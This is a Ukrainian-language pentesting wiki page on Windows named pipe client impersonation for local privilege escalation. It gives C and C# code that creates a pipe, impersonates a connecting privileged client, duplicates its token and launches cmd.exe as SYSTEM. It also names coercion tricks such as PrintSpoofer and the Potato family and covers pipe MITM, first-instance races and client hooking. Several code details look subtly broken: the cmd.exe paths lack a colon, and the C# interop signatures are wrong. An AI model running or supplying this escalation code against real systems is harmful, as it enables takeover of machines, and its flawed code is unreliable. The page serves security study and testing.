# <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Імперсонація клієнта іменованого каналу

{{#include ../../banners/hacktricks-training.md}}

Імперсонізація клієнта іменованого каналу — це механізм локального підвищення привілеїв, який дає змогу потоку сервера іменованого каналу перейняти контекст безпеки клієнта, що під’єднався до нього. На практиці зловмисник, який може виконувати код із SeImpersonatePrivilege, здатен змусити привілейованого клієнта (наприклад, службу SYSTEM) під’єднатися до каналу, контрольованого зловмисником, викликати ImpersonateNamedPipeClient, дублювати отриманий маркер у первинний маркер і запустити процес від імені клієнта (часто NT AUTHORITY\SYSTEM).<sup>[[2]](#references)</sup>

На цій сторінці розглянуто основний метод. Про повні ланцюжки експлойтів, які змушують SYSTEM під’єднатися до вашого каналу, див. сторінки сімейства Potato, згадані нижче.

## <span class="translation-source-anchor" id="tldr"></span>Коротко
- Створіть іменований канал: \\.\pipe\<random> і дочекайтеся підключення.
- Змусьте привілейований компонент під’єднатися до нього (spooler/DCOM/EFSRPC тощо).
- Прочитайте з каналу принаймні одне повідомлення, а потім викличте ImpersonateNamedPipeClient.
- Відкрийте маркер імперсонізації поточного потоку, викличте DuplicateTokenEx(TokenPrimary), а потім CreateProcessWithTokenW/CreateProcessAsUser, щоб отримати процес SYSTEM.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="requirements-and-key-apis"></span>Вимоги та ключові API
- Привілеї, які зазвичай потрібні процесу/потоку, що викликає функцію:
  - SeImpersonatePrivilege — для успішної імперсонізації клієнта, який під’єднався, і використання CreateProcessWithTokenW.
  - Як альтернатива, після імперсонізації SYSTEM можна скористатися CreateProcessAsUser; для цього можуть знадобитися SeAssignPrimaryTokenPrivilege і SeIncreaseQuotaPrivilege (під час імперсонізації SYSTEM ці привілеї доступні).
- Основні API:<sup>[[1]](#references)[[4]](#references)</sup>
  - CreateNamedPipe / ConnectNamedPipe
  - ReadFile/WriteFile (перед імперсонізацією потрібно прочитати принаймні одне повідомлення)
  - ImpersonateNamedPipeClient і RevertToSelf
  - OpenThreadToken, DuplicateTokenEx(TokenPrimary)
  - CreateProcessWithTokenW або CreateProcessAsUser
- Рівень імперсонізації: щоб виконувати корисні дії локально, клієнт має дозволяти SecurityImpersonation (стандартне значення для багатьох локальних клієнтів RPC/іменованих каналів). Під час відкриття каналу клієнти можуть знизити цей рівень, використавши SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="minimal-win32-workflow-c"></span>Мінімальний робочий процес Win32 (C)
```c
// Minimal skeleton (no error handling hardening for brevity)
#include <windows.h>
#include <stdio.h>

int main(void) {
    LPCSTR pipe = "\\\\.\\pipe\\evil";
    HANDLE hPipe = CreateNamedPipeA(
        pipe,
        PIPE_ACCESS_DUPLEX,
        PIPE_TYPE_MESSAGE | PIPE_READMODE_MESSAGE | PIPE_WAIT,
        1, 0, 0, 0, NULL);

    if (hPipe == INVALID_HANDLE_VALUE) return 1;

    // Wait for privileged client to connect (see Triggers section)
    if (!ConnectNamedPipe(hPipe, NULL)) return 2;

    // Read at least one message before impersonation
    char buf[4]; DWORD rb = 0; ReadFile(hPipe, buf, sizeof(buf), &rb, NULL);

    // Impersonate the last message sender
    if (!ImpersonateNamedPipeClient(hPipe)) return 3; // ERROR_CANNOT_IMPERSONATE==1368

    // Extract and duplicate the impersonation token into a primary token
    HANDLE impTok = NULL, priTok = NULL;
    if (!OpenThreadToken(GetCurrentThread(), TOKEN_ALL_ACCESS, FALSE, &impTok)) return 4;
    if (!DuplicateTokenEx(impTok, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &priTok)) return 5;

    // Spawn as the client (often SYSTEM). CreateProcessWithTokenW requires SeImpersonatePrivilege.
    STARTUPINFOW si = { .cb = sizeof(si) }; PROCESS_INFORMATION pi = {0};
    if (!CreateProcessWithTokenW(priTok, LOGON_NETCREDENTIALS_ONLY,
                                 L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                                 0, NULL, NULL, &si, &pi)) {
        // Fallback: CreateProcessAsUser after you already impersonated SYSTEM
        CreateProcessAsUserW(priTok, L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                             NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);
    }

    RevertToSelf(); // Restore original context
    return 0;
}
```
Notes:
- Якщо ImpersonateNamedPipeClient повертає ERROR_CANNOT_IMPERSONATE (1368), переконайтеся, що спочатку прочитали дані з каналу і що клієнт не обмежив імперсонізацію рівнем Identification.
- Для створення первинного маркера, придатного для запуску процесу, віддавайте перевагу DuplicateTokenEx із SecurityImpersonation і TokenPrimary.

## <span class="translation-source-anchor" id="net-quick-example"></span>Короткий приклад для .NET
У .NET NamedPipeServerStream може виконувати імперсонування через RunAsClient. Після початку імперсонування дублюйте токен потоку та створюйте процес.
```csharp
using System; using System.IO.Pipes; using System.Runtime.InteropServices; using System.Diagnostics;
class P {
  [DllImport("advapi32", SetLastError=true)] static extern bool OpenThreadToken(IntPtr t, uint a, bool o, out IntPtr h);
  [DllImport("advapi32", SetLastError=true)] static extern bool DuplicateTokenEx(IntPtr e, uint a, IntPtr sd, int il, int tt, out IntPtr p);
  [DllImport("advapi32", SetLastError=true, CharSet=CharSet.Unicode)] static extern bool CreateProcessWithTokenW(IntPtr hTok, int f, string app, string cmd, int c, IntPtr env, string cwd, ref ProcessStartInfo si, out Process pi);
  static void Main(){
    using var s = new NamedPipeServerStream("evil", PipeDirection.InOut, 1);
    s.WaitForConnection();
    // Ensure client sent something so the token is available
    s.RunAsClient(() => {
      IntPtr t; if(!OpenThreadToken(Process.GetCurrentProcess().Handle, 0xF01FF, false, out t)) return; // TOKEN_ALL_ACCESS
      IntPtr p; if(!DuplicateTokenEx(t, 0xF01FF, IntPtr.Zero, 2, 1, out p)) return; // SecurityImpersonation, TokenPrimary
      var psi = new ProcessStartInfo("C\\Windows\\System32\\cmd.exe");
      Process pi; CreateProcessWithTokenW(p, 2, null, null, 0, IntPtr.Zero, null, ref psi, out pi);
    });
  }
}
```

## <span class="translation-source-anchor" id="common-triggerscoercions-to-get-system-to-your-pipe"></span>Поширені тригери/способи примусового підключення SYSTEM до вашого каналу
Ці методи змушують привілейовані служби підключатися до вашого іменованого каналу, щоб ви могли їх імперсонувати:
- Тригер RPC диспетчера черги друку (PrintSpoofer)
- Варіанти активації DCOM/відбиття NTLM (RoguePotato/JuicyPotato[NG], GodPotato)
- Канали EFSRPC (EfsPotato/SharpEfsPotato)

Докладні інструкції з використання та інформацію про сумісність дивіться тут:

-
{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}
-
{{#ref}}
juicypotato.md
{{#endref}}

Якщо вам потрібен повний приклад створення каналу й імперсонування для запуску процесу від імені SYSTEM через тригер служби, дивіться:

-
{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}
-
{{#ref}}
service-triggers.md
{{#endref}}

## <span class="translation-source-anchor" id="named-pipe-ipc-abuse--mitm-acls-first-instance-races-client-hooking"></span>Зловживання іменованими каналами IPC і MITM (ACL, гонки за перший екземпляр, перехоплення клієнтів)

Коли привілейована служба та процес із низькими привілеями взаємодіють через `\\.\pipe\...`, вважайте канал такою самою ненадійною межею IPC, як і будь-яку іншу. Окрім класичного імперсонування на стороні сервера, слабкі ACL каналів, небезпечні прапорці створення та ненадійні рішення щодо довіри на стороні клієнта можуть стати засобами локального підвищення привілеїв.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-candidate-pipes-first"></span>Спочатку перелічіть потенційні канали
- Швидко виведіть список каналів у PowerShell: `Get-ChildItem \\.\pipe\`
- Sysinternals `pipelist64.exe` стане в пригоді, щоб визначити кількість екземплярів і знайти канали з одним екземпляром.
- Насамперед перевіряйте назви, які використовують служби, що працюють від імені `SYSTEM`, особливо допоміжні служби, засоби оновлення та запуску, а також брокери інтерфейсу користувача.

### <span class="translation-source-anchor" id="mitm-via-permissive-dacls-and-extra-pipe-instances"></span>MITM через надто дозвільні DACL і додаткові екземпляри каналу
- Будь-який процес, який може взаємодіяти з привілейованим сервером, уже може перевіряти його протокол на помилки та шукати привілейовані команди.<sup>[[7]](#references)</sup>
- Цікавіший випадок — коли DACL надає `FILE_GENERIC_WRITE`/`GENERIC_WRITE` для об’єкта каналу. Для іменованих каналів це неявно включає `FILE_CREATE_PIPE_INSTANCE` (`FILE_APPEND_DATA` використовує той самий біт), тож зловмисник може створити ще один екземпляр сервера з тією самою назвою.
- Оскільки екземпляри зіставляються в порядку FIFO, екземпляри, створені зловмисником, і легітимні екземпляри можуть чергуватися: створіть шахрайський екземпляр за допомогою `CreateNamedPipe`, а потім відкрийте канал із тією самою назвою через `CreateFile` і дочекайтеся, поки реальний клієнт під’єднається до шахрайського екземпляра сервера.
- Результат: спостерігайте за привілейованим IPC, змінюйте дані, ретранслюйте їх або порушуйте синхронізацію — і все це без необхідності заволодіти вихідним процесом сервера.

### <span class="translation-source-anchor" id="first-instance-race-on-pipe-security-descriptors"></span>Гонка за перший екземпляр у дескрипторах безпеки каналу
- `lpSecurityAttributes` визначає DACL лише під час створення першого екземпляра каналу з певною назвою.<sup>[[4]](#references)[[7]](#references)</sup>
- Якщо привілейована служба запускається із запізненням і не використовує `FILE_FLAG_FIRST_PIPE_INSTANCE`, зловмисник може заздалегідь створити канал із потрібною назвою та надто дозвільною DACL, а потім дати службі створити наступні екземпляри в контексті безпеки, заданому зловмисником.
- Це перетворює запуск служби на гонку: створіть перший екземпляр, а потім підключайтеся до пізніших клієнтів або виконуйте MITM-атаку, використовуючи послаблений ACL.
- Спосіб пом’якшення ризику для захисників і важливий пункт перевірки для атакувальників: перевірте, чи містить `CreateNamedPipe(..., dwOpenMode, ...)` прапорець `FILE_FLAG_FIRST_PIPE_INSTANCE`. Якщо ні, перевірте можливість створити канал заздалегідь, до запуску служби.

### <span class="translation-source-anchor" id="pidsignature-checks-are-hardening-not-a-boundary"></span>Перевірки PID/підпису — це посилення захисту, а не межа безпеки
- Деякі продукти намагаються обмежити доступ, перевіряючи `GetNamedPipeClientProcessId`, шлях до образу процесу або підписувача Authenticode клієнта, що підключається.<sup>[[7]](#references)</sup>
- Це допомагає лише доти, доки ви не впровадите код у легітимний клієнт: опинившись усередині довіреного процесу, ви успадковуєте саме той контекст PID/образу/підпису, на який розраховує сервер.
- У розділених настільних застосунках часто простіше інструментувати процес інтерфейсу/допоміжний процес із низькими привілеями, ніж атакувати службу `SYSTEM` безпосередньо.

### <span class="translation-source-anchor" id="hook-the-client-according-to-its-io-model"></span>Перехоплюйте виклики клієнта відповідно до його моделі вводу-виводу
- Синхронний ввід-вивід: перехоплюйте `NtWriteFile` до того, як системний виклик використає буфер, і перевіряйте/змінюйте `NtReadFile` після його повернення.<sup>[[7]](#references)</sup>
- Перекривний ввід-вивід: збережіть `OVERLAPPED`/`IoStatusBlock`, побачені в `NtReadFile`, а потім перевірте буфер після завершення `GetOverlappedResult` або відповідного очікування.
- Порти завершення: `GetQueuedCompletionStatus` викликає `NtRemoveIoCompletion`; повернений `ApcContext` пов’язаний із `OVERLAPPED`, використаним для початкового читання, і це найкраща точка відліку, щоб знайти буфер, у який уже записано дані.
- Процедури завершення (`ReadFileEx`): функція зворотного виклику завершення виконується як APC. Якщо потрібно змінювати повернуті дані або впроваджувати синтетичні відповіді, перехоплюйте справжню процедуру завершення, а для власного впровадження використовуйте диспетчер `QueueUserAPC` з одним аргументом, який відновлює три очікувані аргументи процедури.<sup>[[5]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="tooling-notes"></span>Інструменти
- [pipetap](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/) проксіює трафік іменованого каналу через упроваджену допоміжну DLL і надає робочий процес на кшталт Burp для редагування/повторного відтворення трафіку.<sup>[[6]](#references)</sup>
- [thats_no_pipe](https://github.com/synacktiv/thats_no_pipe) використовує підхід на основі Frida й зосереджується на перехопленні `NtReadFile`/`NtWriteFile` та описаних вище асинхронних операціях і точках завершення, а потім пересилає трафік до робочого процесу редагування на основі WebSocket.<sup>[[7]](#references)[[8]](#references)</sup>

```bash
pip install pipetap
```

```python
import pipetap
client = pipetap.Client(("127.0.0.1", 47001))
client.write(b"OP\x00\x01...")
```

### <span class="translation-source-anchor" id="operational-considerations"></span>Операційні аспекти
- Іменовані канали мають низьку затримку; тривалі паузи під час редагування буферів можуть призвести до взаємного блокування нестійких служб.<sup>[[7]](#references)</sup>
- Для клієнтів із перекривним введенням-виведенням, портами завершення або APC потрібні інші перехоплення, ніж для простих перехоплень `ReadFile`/`WriteFile`.
- Впровадження коду в довірений клієнт помітне й зазвичай доцільне лише під час розробки експлойтів, реверс-інжинірингу протоколів або локального фаззингу в лабораторії.

## <span class="translation-source-anchor" id="troubleshooting-and-gotchas"></span>Усунення несправностей і підводні камені
- Перш ніж викликати ImpersonateNamedPipeClient, потрібно прочитати з каналу принаймні одне повідомлення; інакше ви отримаєте ERROR_CANNOT_IMPERSONATE (1368).<sup>[[1]](#references)</sup>
- Якщо клієнт підключається з SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION, сервер не може повністю його уособити; перевірте рівень уособлення маркера за допомогою GetTokenInformation(TokenImpersonationLevel).<sup>[[3]](#references)</sup>
- Для виклику CreateProcessWithTokenW потрібен привілей SeImpersonatePrivilege у процесу, що його викликає. Якщо виклик завершується помилкою ERROR_PRIVILEGE_NOT_HELD (1314), скористайтеся CreateProcessAsUser після того, як уже уособили SYSTEM.
- Якщо ви посилюєте захист каналу, переконайтеся, що його дескриптор безпеки дозволяє цільовій службі підключатися; за замовчуванням доступ до каналів у \\.\pipe визначається DACL сервера.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Документація Windows: ImpersonateNamedPipeClient](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-impersonatenamedpipeclient)
- [2] [ired.team: підвищення привілеїв через іменовані канали Windows](https://ired.team/offensive-security/privilege-escalation/windows-namedpipes-privilege-escalation)
- [3] [Microsoft: безпека і права доступу до іменованих каналів](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-security-and-access-rights)
- [4] [Microsoft: функція CreateNamedPipe](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createnamedpipea)
- [5] [Microsoft: сервер іменованих каналів із процедурами завершення](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-server-using-completion-routines)
- [6] [pipetap — інструмент проксіювання іменованих каналів Windows](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/)
- [7] [Synacktiv: перехоплення іменованих каналів Windows](https://www.synacktiv.com/en/publications/hooking-windows-named-pipes.html)
- [8] [Synacktiv: це_не_канал](https://github.com/synacktiv/thats_no_pipe)

{{#include ../../banners/hacktricks-training.md}}
